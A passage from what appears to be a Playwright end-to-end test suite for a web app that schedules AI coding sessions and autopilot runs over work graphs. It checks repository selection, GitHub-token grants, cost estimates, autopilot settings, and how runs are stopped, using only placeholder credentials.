      data: { kind: 'github-user', name: 'wide', secret: 'github_pat_many', config: {} },
    })
  ).json();
  try {
    const name = await workGraph(page, []);
    const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
    const title = `Package the operator ${Math.random().toString(36).slice(2, 8)}`;
    const item = await (await page.request.post(`/api/v1/work/graphs/${graph}/items`, { data: { title } })).json();
    await page.request.post(`/api/v1/work/items/${item.id}/links`, {
      data: { kind: 'issue', target: 'bo0tzz/aur-operator#1', role: 'completes' },
    });
    await page.request.put(`/api/v1/work/graphs/${graph}/autopilot/settings`, {
      data: {
        account: null,
        slots: 2,
        grants: [{ capability: 'repo', params: { repo: 'bo0tzz/aur-operator', branches: 'named' }, credential: token.id }],
      },
    });

    await page.goto(`/new?item=${item.id}`);
    const card = page.getByTestId('starting-card');
    const row = card.getByTestId('starting-repo');
    // The token reaches more than it lists, so the repository it doesn't list is in its own field.
    await expect(row.getByTestId('starting-unlisted-repo')).toHaveValue('bo0tzz/aur-operator');
    await expect(row.getByRole('combobox', { name: 'Act as' })).toContainText('bo0tzz (wide)');
    await expect(card.getByTestId('starting-source')).toHaveText('Added bo0tzz/aur-operator, from the work item');
    const created = page.waitForRequest((request) => request.url().endsWith('/api/v1/sessions') && request.method() === 'POST');
    await page.getByRole('textbox', { name: 'Prompt' }).press('Enter');
    const grants: { capability: string; params?: { repo?: string; branches?: string }; credential?: string }[] = (await created).postDataJSON().grants;
    expect(grants.filter((grant) => grant.capability === 'repo')).toEqual([
      { capability: 'repo', params: { repo: 'bo0tzz/aur-operator', branches: 'named' }, credential: token.id },
    ]);
    await expect(page.getByTestId('session-subtitle')).toHaveText('bo0tzz/aur-operator');
  } finally {
    await deleteGitHubTokens(page);
  }
});

test('a repository the message names comes before the one the work item links', async ({ page }) => {
  const graph = '0192f000-0000-7000-8000-000000000001';
  const title = `Bump the parser ${Math.random().toString(36).slice(2, 8)}`;
  const item = await (await page.request.post(`/api/v1/work/graphs/${graph}/items`, { data: { title } })).json();
  await page.request.post(`/api/v1/work/items/${item.id}/links`, {
    data: { kind: 'issue', target: 'bo0tzz/sloppod#77', role: 'completes' },
  });
  await page.goto(`/new?item=${item.id}`);
  const card = page.getByTestId('starting-card');
  const repo = card.getByTestId('starting-repo').getByRole('combobox', { name: 'Repository' });
  await expect(repo).toHaveValue('bo0tzz/sloppod');
  await expect(card.getByTestId('starting-source')).toHaveText('Added bo0tzz/sloppod, from the work item');

  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill(`Work on "${title}", in bo0tzz/memini.`);
  await expect(repo).toHaveValue('bo0tzz/memini');
  await expect(card.getByTestId('starting-source')).toHaveText('Added bo0tzz/memini, named in your message');
  const created = page.waitForRequest((request) => request.url().endsWith('/api/v1/sessions') && request.method() === 'POST');
  await box.press('Enter');
  const grants: { capability: string; params?: { repo?: string } }[] = (await created).postDataJSON().grants;
  expect(grants.filter((grant) => grant.capability === 'repo').map((grant) => grant.params?.repo)).toEqual(['bo0tzz/memini']);
});

test('a draft typed while the item it was opened for loads is kept', async ({ page }) => {
  const graph = '0192f000-0000-7000-8000-000000000001';
  const title = `Trim the logs ${Math.random().toString(36).slice(2, 8)}`;
  const item = await (await page.request.post(`/api/v1/work/graphs/${graph}/items`, { data: { title } })).json();
  let release = () => {};
  const released = new Promise<void>((resolve) => (release = resolve));
  await page.route(`**/api/v1/work/items/${item.id}`, async (route) => {
    await released;
    await route.continue();
  });

  await page.goto(`/new?item=${item.id}`);
  const prompt = page.getByRole('textbox', { name: 'Prompt' });
  await prompt.fill('Only the noisy ones');
  release();
  await expect(page.getByTestId('new-work-item')).toContainText(title);
  await expect(prompt).toHaveValue('Only the noisy ones');
});

test("the line an item fills in isn't kept as a draft for the next item opened", async ({ page }) => {
  const graph = '0192f000-0000-7000-8000-000000000001';
  const suffix = Math.random().toString(36).slice(2, 8);
  const add = async (title: string) => (await page.request.post(`/api/v1/work/graphs/${graph}/items`, { data: { title } })).json();
  const first = await add(`Sweep the board ${suffix}`);
  const second = await add(`Fix the pace ${suffix}`);
  const prompt = page.getByRole('textbox', { name: 'Prompt' });

  await page.goto(`/new?item=${first.id}`);
  await expect(prompt).toHaveValue(`Work on "${first.title}".`);
  await page.goto('/settings');
  await page.goto(`/new?item=${second.id}`);
  await expect(page.getByTestId('new-work-item')).toContainText(second.title);
  await expect(prompt).toHaveValue(`Work on "${second.title}".`);

  // Edited, it's the user's.
  await prompt.fill(`Work on "${second.title}", gently.`);
  await page.goto('/settings');
  await page.goto('/new');
  await expect(prompt).toHaveValue(`Work on "${second.title}", gently.`);
});

test("an item's repository goes with it when another item is picked instead", async ({ page }) => {
  const graph = '0192f000-0000-7000-8000-000000000001';
  const add = async (title: string) =>
    (await page.request.post(`/api/v1/work/graphs/${graph}/items`, { data: { title, after: null } })).json();
  const suffix = Math.random().toString(36).slice(2, 8);
  const withRepo = await add(`Fix the exporter ${suffix}`);
  await page.request.post(`/api/v1/work/items/${withRepo.id}/links`, {
    data: { kind: 'issue', target: 'bo0tzz/memini#7', role: 'completes' },
  });
  const without = await add(`Think about naming ${suffix}`);

  await page.goto(`/new?item=${withRepo.id}`);
  const repo = page.getByTestId('starting-card').getByTestId('starting-repo').getByRole('combobox', { name: 'Repository' });
  await expect(repo).toHaveValue('bo0tzz/memini');
  await page.getByRole('button', { name: 'Not for this item' }).click();
  await page.getByTestId('new-ready').getByRole('button', { name: without.title }).click();
  await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/);
  const session = await (await page.request.get(`/api/v1/sessions/${page.url().split('/').pop()}`)).json();
  expect(session.repo).toBeNull();
});

test('a work graph hands an account to autopilot until a time, and stops it', async ({ page }) => {
  const name = await workGraph(page, ['Overnight']);
  await page.getByRole('tab', { name: 'Autopilot' }).click();
  const autopilot = page.getByTestId('autopilot');
  const start = autopilot.getByTestId('autopilot-start');
  // Nothing runs before an account is chosen.
  await expect(start.getByRole('button', { name: 'Start a run' })).toBeDisabled();
  await expect(start.getByTestId('autopilot-no-account')).toHaveText('no account');

  const settings = autopilot.getByTestId('autopilot-settings');
  await settings.getByRole('combobox', { name: 'Account' }).click();
  await page.getByRole('option', { name: 'Personal' }).click();
  await settings.getByTestId('autopilot-slots').fill('3');
  await expect(settings.getByTestId('autopilot-excluded')).toHaveValue('docs/adr/');
  // A run starts with the settings as saved, so it waits on them being saved.
  await expect(start.getByTestId('autopilot-unsaved')).toBeVisible();
  await expect(start.getByRole('button', { name: 'Start a run' })).toBeDisabled();
  await settings.getByRole('button', { name: 'Save' }).click();

  await expect(start.getByTestId('autopilot-unsaved')).toHaveCount(0);
  await expect(start.getByRole('button', { name: 'Start a run' })).toBeEnabled();
  // A Claude account has windows: the run ends at the end of one of them, picked by how many.
  await start.getByRole('combobox', { name: 'Until' }).click();
  await expect(page.getByRole('option', { name: '(1 window)' })).toBeVisible();
  await expect(page.getByRole('option', { name: '(1 window) ~5.0% of the week' })).toBeVisible();
  await page.getByRole('option', { name: '(2 windows)' }).click();
  // Each end comes with how much of the week the run could use, as a suggested run does.
  const projection = start.getByTestId('autopilot-projection');
  await expect(projection.getByTestId('autopilot-projection-left')).toHaveText('100%');
  await expect(projection.getByTestId('autopilot-projection-estimate')).toHaveText('~10%');
  await projection.getByTestId('autopilot-projection-why').locator('summary').click();
  await expect(projection.locator('[data-testid="autopilot-projection-cap"][data-binding="true"]')).toHaveAttribute('data-cap', 'windows');
  await start.getByRole('button', { name: 'Start a run' }).click();
  const run = autopilot.getByTestId('autopilot-run');
  await expect(run.getByTestId('autopilot-account')).toHaveText('Personal');
  await expect(run.getByTestId('autopilot-state')).toHaveText('pacing');
  await expect(run.getByTestId('autopilot-pace-rate')).toHaveText('not measured');
  await expect(run.getByTestId('autopilot-pace-slots')).toHaveText('3');
  await expect(run.getByTestId('autopilot-no-sessions')).toBeVisible();

  // The home page has the run as a row of figures, not what it runs: its graph's name links to the graph's autopilot.
  const graphUrl = page.url();
  await page.goto('/');
  const overview = page.locator(`[data-testid="autopilot-overview-run"][data-graph="${name}"]`);
  await expect(overview.getByTestId('autopilot-overview-ends')).toHaveText(/\d:\d\d/);
  await expect(overview.getByTestId('autopilot-slots-figure')).toHaveText('0 / — / 3');
  await expect(overview.getByTestId('autopilot-overview-state')).toHaveText('pacing');
  await expect(overview.getByTestId('autopilot-overview-on-you')).toHaveCount(0);
  await expect(overview.getByTestId('autopilot-pace')).toHaveCount(0);
  await overview.getByTestId('autopilot-overview-graph').click();
  await expect(page).toHaveURL(/view=autopilot/);
  await page.goto(graphUrl);

  await run.getByRole('button', { name: 'Stop and park them' }).click();
  await expect(run).toHaveCount(0);
  // Past runs are rows: when, how it ended (the whole of it in the badge's tooltip), on what, and what came of it.
  const past = autopilot.getByTestId('autopilot-past-run');
  await expect(past).toHaveCount(1);
  await expect(past.getByTestId('autopilot-past-how')).toHaveAttribute('data-reason', 'stopped');
  await expect(past.getByTestId('autopilot-past-how')).toHaveAttribute('title', 'Stopped: its sessions parked');
  await expect(past.getByTestId('autopilot-past-account')).toHaveText('Personal');
  await expect(past.getByTestId('autopilot-past-sessions')).toHaveText('0');
  // The settings stay for the next run.
  await page.reload();
  await expect(page.getByTestId('autopilot-slots')).toHaveValue('3');
});

test('a wrapped-up item shows where its work is, until a session takes it up again', async ({ page }) => {
  const name = await workGraph(page, ['Half done']);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  const item = (await (await page.request.get(`/api/v1/work/graphs/${graph}`)).json()).items.find(
    (i: { title: string }) => i.title === 'Half done',
  );
  const session = await (await page.request.post('/api/v1/sessions', { data: { prompt: 'Work on it', work_item: item.id, grants: [] } })).json();
  await page.request.post('/_mock/wrap-up', {
    data: { item: item.id, session: session.id, note: 'The parser is done; the docs are left.', branch: 'sloppod/0123abcd' },
  });
  await page.reload();

  // Back among what's ready, with its branch.
  const row = workItemIn(page, 'work-ready', 'Half done');
  await expect(row.getByTestId('work-wrapped-up')).toBeVisible();
  await expect(row).toContainText('sloppod/0123abcd');
  const detail = await openWorkItem(page, 'Half done');
  await expect(detail.getByTestId('work-wrapped-up')).toContainText('The parser is done; the docs are left.');
  await expect(detail.getByTestId('work-history')).toContainText('wrapped it up');
  await page.keyboard.press('Escape');

  // A session linking it again clears it.
  await page.request.post('/api/v1/sessions', { data: { prompt: 'Carry on', work_item: item.id, grants: [] } });
  await page.reload();
  await expect(page.getByTestId('work-tree').locator('[data-testid="work-item"][data-title="Half done"]').getByTestId('work-wrapped-up')).toHaveCount(0);
});

test('a work graph shows what its items cost and are likely to cost, once it has enough to go by', async ({ page }) => {
  const name = await workGraph(page, ['Next up', 'Finished']);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  const items = (await (await page.request.get(`/api/v1/work/graphs/${graph}`)).json()).items as { id: string; title: string }[];
  const id = (title: string) => items.find((i) => i.title === title)!.id;
  await page.request.post(`/api/v1/work/items/${id('Finished')}/state`, { data: { state: 'done' } });

  // Too few costed items: no estimates, and the graph says so.
  await page.request.post('/_mock/costs', { data: { graph, costed: 3 } });
  await page.reload();
  await expect(page.getByTestId('work-no-estimates')).toContainText('3 of the 10');
  await expect(page.getByTestId('work-cost')).toHaveCount(0);
  let detail = await openWorkItem(page, 'Next up');
  await expect(detail.getByTestId('work-item-cost')).toHaveText('No estimate yet.');
  await page.keyboard.press('Escape');

  // Enough, in dollars while the account's window isn't fitted.
  const estimate = { usd: 4.8, low: 3.3, high: 7, mean_usd: 6, ancestor: null, neighbours: 12, model: false, graph_usd: 4.8, model_usd: null };
  await page.request.post('/_mock/costs', {
    data: {
      graph,
      costed: 12,
      enough: true,
      spread: 1.46,
      items: {
        [id('Next up')]: { actual: null, estimate, started: null },
        [id('Finished')]: { actual: 6.2, estimate: null, started: 4.1 },
      },
    },
  });
  await page.reload();
  await expect(page.getByTestId('work-no-estimates')).toHaveCount(0);
  await expect(workItemIn(page, 'work-ready', 'Next up').getByTestId('work-cost')).toHaveText('≈ $4.80');
  detail = await openWorkItem(page, 'Next up');
  await expect(detail.getByTestId('work-item-cost')).toHaveText("≈ $4.80 ($3.30–$7.00), from all 12 costed items; no model's estimate yet.");
  await page.keyboard.press('Escape');

  // As a share of the window, once a dollar's share is known; a done item shows its cost and what it was estimated at.
  await page.request.post('/_mock/costs', {
    data: {
      graph,
      costed: 12,
      enough: true,
      window_per_dollar: 0.01,
      items: { [id('Finished')]: { actual: 6.2, estimate: null, started: 4.1 } },
    },
  });
  await page.reload();
  await page.getByLabel('Show done and dropped items').check();
  await expect(page.getByTestId('work-tree').locator('[data-testid="work-item"][data-title="Finished"]').getByTestId('work-cost')).toHaveText('6.2%');
  detail = await openWorkItem(page, 'Finished');
  await expect(detail.getByTestId('work-item-cost')).toHaveText('Cost 6.2% of a window; estimated at ≈ 4.1% when its work started.');
});

test('starting a session for an item shows its estimate, as the graph does', async ({ page }) => {
  const name = await workGraph(page, ['Estimated', 'Unestimated']);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  const items = (await (await page.request.get(`/api/v1/work/graphs/${graph}`)).json()).items as { id: string; title: string }[];
  const id = (title: string) => items.find((i) => i.title === title)!.id;
  const estimate = { usd: 4.8, low: 3.3, high: 7, mean_usd: 6, ancestor: null, neighbours: 12, model: false };
  await page.request.post('/_mock/costs', {
    data: { graph, costed: 12, enough: true, spread: 1.46, items: { [id('Estimated')]: { actual: null, estimate, started: null } } },
  });

  const sentence = "≈ $4.80 ($3.30–$7.00), from all 12 costed items; no model's estimate yet";

  // The ready items offered start a session at once, so they show their estimates before one is clicked.
  await page.goto('/new');
  const ready = page.getByTestId('new-ready');
  const offered = (title: string) => ready.getByRole('button', { name: new RegExp(`^${title}`) });
  await expect(offered('Estimated').getByTestId('new-ready-cost')).toHaveText('≈ $4.80');
  await expect(offered('Estimated').getByTestId('new-ready-cost')).toHaveAttribute('title', sentence);
  await expect(offered('Unestimated').getByTestId('new-ready-cost')).toHaveCount(0);

  await page.goto(`/new?item=${id('Estimated')}`);
  const cost = page.getByTestId('new-work-item').getByTestId('new-work-item-cost');
  await expect(cost).toHaveText('≈ $4.80');
  await expect(cost).toHaveAttribute('title', sentence);

  // An item without an estimate shows none, once its graph's costs have come.
  const loaded = Promise.all(
    [`/work/graphs/${graph}/costs`, `/work/graphs/${graph}`].map((path) => page.waitForResponse((r) => r.url().endsWith(path))),
  );
  await page.goto(`/new?item=${id('Unestimated')}`);
  await loaded;
  await expect(page.getByTestId('new-work-item')).toContainText('Unestimated');
  await expect(page.getByTestId('new-work-item-cost')).toHaveCount(0);
});

test("autopilot's settings give its sessions a repository acting as one of the user's GitHub tokens", async ({ page }) => {
  const token = (await (
    await page.request.post('/api/v1/credentials', {
      data: { kind: 'github-user', name: 'mine', secret: 'github_pat_x', config: {} },
    })
  ).json()) as { id: string };
  const name = await workGraph(page, ['Overnight']);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  try {
    // Grants set through the API that the form doesn't list as repositories are kept as they are.
    const work = { capability: 'work', params: { graph, level: 'read' } };
    await page.request.put(`/api/v1/work/graphs/${graph}/autopilot/settings`, {
      data: { account: null, slots: 2, grants: [work, { capability: 'packages' }] },
    });
    const saved = async () => (await (await page.request.get(`/api/v1/work/graphs/${graph}/autopilot`)).json()).settings.grants;
    await page.reload();
    await page.getByRole('tab', { name: 'Autopilot' }).click();
    const autopilot = page.getByTestId('autopilot');
    const settings = autopilot.getByTestId('autopilot-settings');
    const unsaved = autopilot.getByTestId('autopilot-unsaved');
    await expect(settings.getByTestId('autopilot-repo')).toHaveCount(0);

    // Added acting as the token, it's offered what the token reaches. Saved before one is picked, nothing is saved.
    await settings.getByRole('button', { name: 'Add repository' }).click();
    const row = settings.getByTestId('autopilot-repo');
    await settings.getByRole('button', { name: 'Save settings' }).click();
    await expect(page.getByText('Choose a repository for each row, or remove it.')).toBeVisible();
    expect(await saved()).toEqual([work, { capability: 'packages' }]);
    await row.getByRole('combobox', { name: 'Act as' }).click();
    await page.getByRole('option', { name: 'bo0tzz (mine)' }).click();
    await row.getByRole('combobox', { name: 'Repository' }).click();
    await expect(page.getByTestId('repo-options').getByRole('option')).toHaveText(['bo0tzz/dotfiles', 'bo0tzz/sloppod (read-only)']);
    await page.getByRole('option', { name: 'bo0tzz/dotfiles' }).click();
    await expect(unsaved).toBeVisible();
    await settings.getByRole('button', { name: 'Save settings' }).click();
    await expect(unsaved).toHaveCount(0);
    expect(await saved()).toEqual([
      { capability: 'repo', params: { repo: 'bo0tzz/dotfiles' }, credential: token.id },
      work,
      { capability: 'packages' },
    ]);

    // As saved, it shows again after a reload.
    await page.reload();
    await page.getByRole('tab', { name: 'Autopilot' }).click();
    await expect(row.getByRole('combobox', { name: 'Act as' })).toContainText('bo0tzz (mine)');
    await expect(row.getByRole('combobox', { name: 'Repository' })).toHaveValue('bo0tzz/dotfiles');
    await expect(unsaved).toHaveCount(0);

    // Changed to the App, it keeps its repository until another is picked from what the App reaches.
    await row.getByRole('combobox', { name: 'Act as' }).click();
    await page.getByRole('option', { name: 'The GitHub App' }).click();
    await expect(row.getByRole('combobox', { name: 'Repository' })).toHaveValue('bo0tzz/dotfiles');
    await row.getByRole('combobox', { name: 'Repository' }).click();
    await page.getByRole('option', { name: 'bo0tzz/sloppod' }).click();
    await settings.getByRole('button', { name: 'Save settings' }).click();
    await expect(unsaved).toHaveCount(0);
    expect(await saved()).toEqual([{ capability: 'repo', params: { repo: 'bo0tzz/sloppod' } }, work, { capability: 'packages' }]);

    // Removed, the other grants stay.
    await row.getByRole('button', { name: 'Remove repository' }).click();
    await expect(unsaved).toBeVisible();
    await settings.getByRole('button', { name: 'Save settings' }).click();
    await expect(unsaved).toHaveCount(0);
    expect(await saved()).toEqual([work, { capability: 'packages' }]);
  } finally {
    await page.request.delete(`/api/v1/credentials/${token.id}`);
  }
  // Saved acting as a token deleted since, the row says so, and can still be changed to act as the App.
  await page.reload();
  await page.getByRole('tab', { name: 'Autopilot' }).click();
  const autopilot = page.getByTestId('autopilot');
  await expect(autopilot.getByTestId('autopilot-repo-token-gone')).toHaveCount(0);
  await page.request.put(`/api/v1/work/graphs/${graph}/autopilot/settings`, {
    data: { account: null, slots: 2, grants: [{ capability: 'repo', params: { repo: 'bo0tzz/dotfiles' }, credential: token.id }] },
  });
  await page.reload();
  await page.getByRole('tab', { name: 'Autopilot' }).click();
  const row = autopilot.getByTestId('autopilot-repo');
  await expect(autopilot.getByTestId('autopilot-repo-token-gone')).toBeVisible();
  await expect(row.getByRole('combobox', { name: 'Act as' })).toContainText('A deleted token');
  await row.getByRole('combobox', { name: 'Act as' }).click();
  await page.getByRole('option', { name: 'The GitHub App' }).click();
  await expect(autopilot.getByTestId('autopilot-repo-token-gone')).toHaveCount(0);
});

test('a run stopped to wrap up starts nothing more and ends 20 minutes on', async ({ page }) => {
  const name = await workGraph(page, ['Overnight']);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  const account = (await (await page.request.get('/api/v1/credentials')).json()).find((c: { kind: string }) => c.kind === 'claude').id;
  // A saved path may hold a space: the form shows it as saved, not as an edit to save first.
  await page.request.put(`/api/v1/work/graphs/${graph}/autopilot/settings`, { data: { account, slots: 2, excluded_paths: ['private docs/'] } });
  await page.reload();
  await page.getByRole('tab', { name: 'Autopilot' }).click();
  const autopilot = page.getByTestId('autopilot');
  await expect(autopilot.getByTestId('autopilot-excluded')).toHaveValue('private docs/');
  await expect(autopilot.getByTestId('autopilot-unsaved')).toHaveCount(0);
  // Saved from the form, it stays one path rather than splitting at the space.
  await autopilot.getByTestId('autopilot-excluded').fill('private docs/, docs/adr/');
  await expect(autopilot.getByTestId('autopilot-unsaved')).toBeVisible();
  await autopilot.getByRole('button', { name: 'Save settings' }).click();
  await expect(autopilot.getByTestId('autopilot-unsaved')).toHaveCount(0);
  const saved = (await (await page.request.get(`/api/v1/work/graphs/${graph}/autopilot`)).json()).settings.excluded_paths;
  expect(saved).toEqual(['private docs/', 'docs/adr/']);
  await autopilot.getByRole('button', { name: 'Start a run' }).click();
  const run = autopilot.getByTestId('autopilot-run');
  await expect(run.getByTestId('autopilot-state')).toHaveText('pacing');

  await run.getByTestId('autopilot-wrap-up').click();
  await expect(run.getByTestId('autopilot-state')).toHaveText('draining');
  await expect(run.getByTestId('autopilot-wrap-up')).toHaveCount(0);
  const ends = (await (await page.request.get(`/api/v1/work/graphs/${graph}/autopilot`)).json()).run.ends_at;
  expect(Date.parse(ends) - Date.now()).toBeLessThanOrEqual(20 * 60_000);
  // Parked now, it stops holding the account, which other tests use.
  await run.getByRole('button', { name: 'Stop and park them now' }).click();
  await expect(run).toHaveCount(0);
});

test("turning off a run's approval hides the paths it leaves out and saves", async ({ page }) => {
  const name = await workGraph(page, ['Reviewed by hand']);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  await page.reload();
  await page.getByRole('tab', { name: 'Autopilot' }).click();
  const autopilot = page.getByTestId('autopilot');
  const approve = autopilot.getByRole('checkbox', { name: "Approve the run's pull requests" });
  await expect(approve).toBeChecked();
  await expect(autopilot.getByTestId('autopilot-excluded')).toBeVisible();
  await approve.click();
  await expect(autopilot.getByTestId('autopilot-excluded')).toHaveCount(0);
  await expect(autopilot.getByTestId('autopilot-unsaved')).toBeVisible();
  await autopilot.getByRole('button', { name: 'Save settings' }).click();
  await expect(autopilot.getByTestId('autopilot-unsaved')).toHaveCount(0);
  const saved = (await (await page.request.get(`/api/v1/work/graphs/${graph}/autopilot`)).json()).settings;
  expect(saved.auto_approve).toBe(false);
  // The paths stay as they were, for when it's turned on again.
  expect(saved.excluded_paths).toEqual(['docs/adr/']);
  await page.reload();
  await page.getByRole('tab', { name: 'Autopilot' }).click();
  await expect(approve).not.toBeChecked();
});

test('the graph page follows the run as the runtime changes it, and keeps grants set through the API', async ({ page }) => {
  await page.clock.install();
  const name = await workGraph(page, ['Later']);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  const account = (await (await page.request.get('/api/v1/credentials')).json()).find((c: { kind: string }) => c.kind === 'claude').id;
  const repo = { capability: 'repo', params: { repo: 'bo0tzz/dotfiles', branches: 'named' } };
  await page.request.put(`/api/v1/work/graphs/${graph}/autopilot/settings`, {
    data: { account, slots: 2, grants: [repo, { capability: 'packages' }], excluded_paths: ['docs/adr/'] },
  });
  await page.reload();
  await page.getByRole('tab', { name: 'Autopilot' }).click();
  const autopilot = page.getByTestId('autopilot');
  await expect(autopilot.getByTestId('autopilot-repo').getByRole('combobox', { name: 'Repository' })).toHaveValue('bo0tzz/dotfiles');
  await autopilot.getByTestId('autopilot-slots').fill('4');
  await autopilot.getByTestId('autopilot-settings').getByRole('button', { name: 'Save' }).click();
  await expect
    .poll(async () => (await (await page.request.get(`/api/v1/work/graphs/${graph}/autopilot`)).json()).settings)
    .toMatchObject({ slots: 4, grants: [repo, { capability: 'packages' }] });

  await autopilot.getByRole('button', { name: 'Start a run' }).click();
  await expect(autopilot.getByTestId('autopilot-run')).toBeVisible();
  // The items view says it's running.
  await page.getByRole('tab', { name: 'Items' }).click();
  await expect(page.getByTestId('work-autopilot-running')).toContainText('Autopilot is running');
  // Stopped elsewhere, it's shown as past once the page looks again, without a reload, and the items view stops saying so.
  const run = (await (await page.request.get(`/api/v1/work/graphs/${graph}/autopilot`)).json()).run;
  await page.request.post(`/api/v1/work/autopilot/runs/${run.id}/stop`, { data: { sessions: 'finish' } });
  await page.clock.fastForward(16_000);
  await expect(page.getByTestId('work-autopilot-running')).toHaveCount(0);
  await page.getByRole('tab', { name: 'Autopilot' }).click();
  await expect(autopilot.getByTestId('autopilot-run')).toHaveCount(0);
  await expect(autopilot.getByTestId('autopilot-past-how')).toHaveAttribute('title', 'Stopped: its sessions let go');
});

test('starting a session for an item that waits on others offers a run aimed at it, which goes until that is done', async ({ page }) => {
  const name = await workGraph(page, ['Elsewhere', 'Design', 'Build', 'Ship']);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  const ids: Record<string, string> = Object.fromEntries(
    (await (await page.request.get(`/api/v1/work/graphs/${graph}`)).json()).items.map((i: { id: string; title: string }) => [i.title, i.id]),
  );
  // Design blocks Build, which blocks Ship; Build and Ship are marked, Design isn't.
  await page.request.post(`/api/v1/work/items/${ids.Design}/blocks`, { data: { item: ids.Build } });
  await page.request.post(`/api/v1/work/items/${ids.Build}/blocks`, { data: { item: ids.Ship } });
  for (const title of ['Elsewhere', 'Build', 'Ship']) await page.request.patch(`/api/v1/work/items/${ids[title]}`, { data: { unattended: true } });
  const account = (await (await page.request.get('/api/v1/credentials')).json()).find((c: { name: string }) => c.name === 'Personal').id;
  await page.request.put(`/api/v1/work/graphs/${graph}/autopilot/settings`, { data: { account, slots: 2 } });

  // An item that waits on nothing is just a session.
  await page.goto(`/new?item=${ids.Elsewhere}`);
  await expect(page.getByTestId('new-work-item')).toContainText('Elsewhere');
  await expect(page.getByTestId('aimed-run-offer')).toHaveCount(0);

  // Ship lists what it needs, each with its state and mark, and what a run can't start.
  await page.goto(`/new?item=${ids.Ship}`);
  const offer = page.getByTestId('aimed-run-offer');
  await expect(offer.getByTestId('autopilot-needs-count')).toHaveText('2');
  await expect(offer.getByTestId('autopilot-needs-unmarked')).toHaveText('1');
  const needs = offer.getByTestId('autopilot-need');
  await expect(needs.getByRole('link')).toHaveText(['Design', 'Build', 'Ship']);
  await expect(needs.getByTestId('autopilot-need-state')).toHaveText(['open', 'open', 'open']);
  await expect(needs.getByTestId('autopilot-need-mark')).toHaveText(['not marked', 'unattended', 'unattended']);
  await expect(needs.filter({ hasText: 'Design' }).getByRole('link')).toHaveAttribute('href', `/work/${graph}?item=${ids.Design}`);
  await expect(offer).not.toContainText('Elsewhere');
  await expect(offer.getByTestId('aimed-run-account')).toHaveText('Personal');
  // Marked, Design no longer holds it up.
  await page.request.patch(`/api/v1/work/items/${ids.Design}`, { data: { unattended: true } });
  await page.reload();
  await expect(offer.getByTestId('autopilot-needs-unmarked')).toHaveText('0');
  await expect(needs.getByTestId('autopilot-need-mark')).toHaveText(['unattended', 'unattended', 'unattended']);
  await expect(offer.getByRole('checkbox', { name: 'Groom them' })).toHaveCount(0);
  await offer.getByRole('button', { name: "Run autopilot until it's done" }).click();
  await expect(page).toHaveURL(new RegExp(`/work/${graph}\\?view=autopilot$`));
  const run = page.getByTestId('autopilot').getByTestId('autopilot-run');
  await expect(run.getByTestId('autopilot-target')).toHaveText('Ship');
  await expect(run.getByTestId('autopilot-ends')).toHaveCount(0);
  // While it runs, another can't be aimed.
  await page.goto(`/new?item=${ids.Ship}`);
  await expect(offer.getByTestId('aimed-run-blocked')).toHaveAttribute('data-why', 'running');
  await expect(offer.getByRole('button', { name: "Run autopilot until it's done" })).toHaveCount(0);
  // Stopped, so the account is free for the tests after.
  await page.goto(`/work/${graph}?view=autopilot`);
  await run.getByRole('button', { name: 'Stop and park them' }).click();
  await expect(run).toHaveCount(0);
});

test('an autopilot run with nothing it may start says what it waits on, and one stuck on you ends', async ({ page }) => {
  const name = await workGraph(page, ['Design', 'Review', 'Ship']);
  const graph = (await (await page.request.get('/api/v1/work/graphs')).json()).find((g: { name: string }) => g.name === name).id;
  const ids: Record<string, string> = Object.fromEntries(
    (await (await page.request.get(`/api/v1/work/graphs/${graph}`)).json()).items.map((i: { id: string; title: string }) => [i.title, i.id]),
  );
  // Ship waits on Design, which isn't marked, and on Review, which a session is on.
  await page.request.post(`/api/v1/work/items/${ids.Design}/blocks`, { data: { item: ids.Ship } });
  await page.request.post(`/api/v1/work/items/${ids.Review}/blocks`, { data: { item: ids.Ship } });
  await page.request.patch(`/api/v1/work/items/${ids.Ship}`, { data: { unattended: true } });
  const session = await createSession(page, 'Review the design');
  await page.request.post(`/api/v1/work/items/${ids.Review}/links`, { data: { kind: 'session', target: session, role: 'completes' } });
  const account = (await (await page.request.get('/api/v1/credentials')).json()).find((c: { name: string }) => c.name === 'Personal').id;
  await page.request.put(`/api/v1/work/graphs/${graph}/autopilot/settings`, { data: { account, slots: 2 } });
  await page.request.post(`/api/v1/work/graphs/${graph}/autopilot/runs`, { data: { target: ids.Ship } });
  await page.request.post('/_mock/nothing-ready', { data: { graph } });

  await page.goto(`/work/${graph}?view=autopilot`);
  const run = page.getByTestId('autopilot').getByTestId('autopilot-run');
  // Stuck, its badge says until when; the reason it waits is the runtime's.
  await expect(run.getByTestId('autopilot-state')).toHaveAttribute('data-state', 'stuck');
  await expect(run.getByTestId('autopilot-state')).toContainText('stuck until');
  const onYou = run.getByTestId('autopilot-waiting-on-you');
  await expect(onYou.getByTestId('autopilot-waiting-item')).toHaveText(['Design']);
  await expect(onYou.getByRole('link', { name: 'Design' })).toHaveAttribute('href', `/work/${graph}?item=${ids.Design}`);
  const onSessions = run.getByTestId('autopilot-waiting-on-sessions');
  await expect(onSessions.getByTestId('autopilot-waiting-item')).toHaveText(['Review']);
  await expect(onSessions.getByRole('link', { name: 'Review' })).toHaveAttribute('href', `/sessions/${session}`);
  await expect(run).not.toContainText('Waiting on');

  // The home card counts what waits on you, and links to the list on the graph's autopilot.
  await page.goto('/');
  const overview = page.locator(`[data-testid="autopilot-overview-run"][data-graph="${name}"]`);
  await expect(overview.getByTestId('autopilot-overview-target')).toHaveText('Ship');
  await expect(overview.getByTestId('autopilot-overview-state')).toHaveAttribute('data-state', 'stuck');
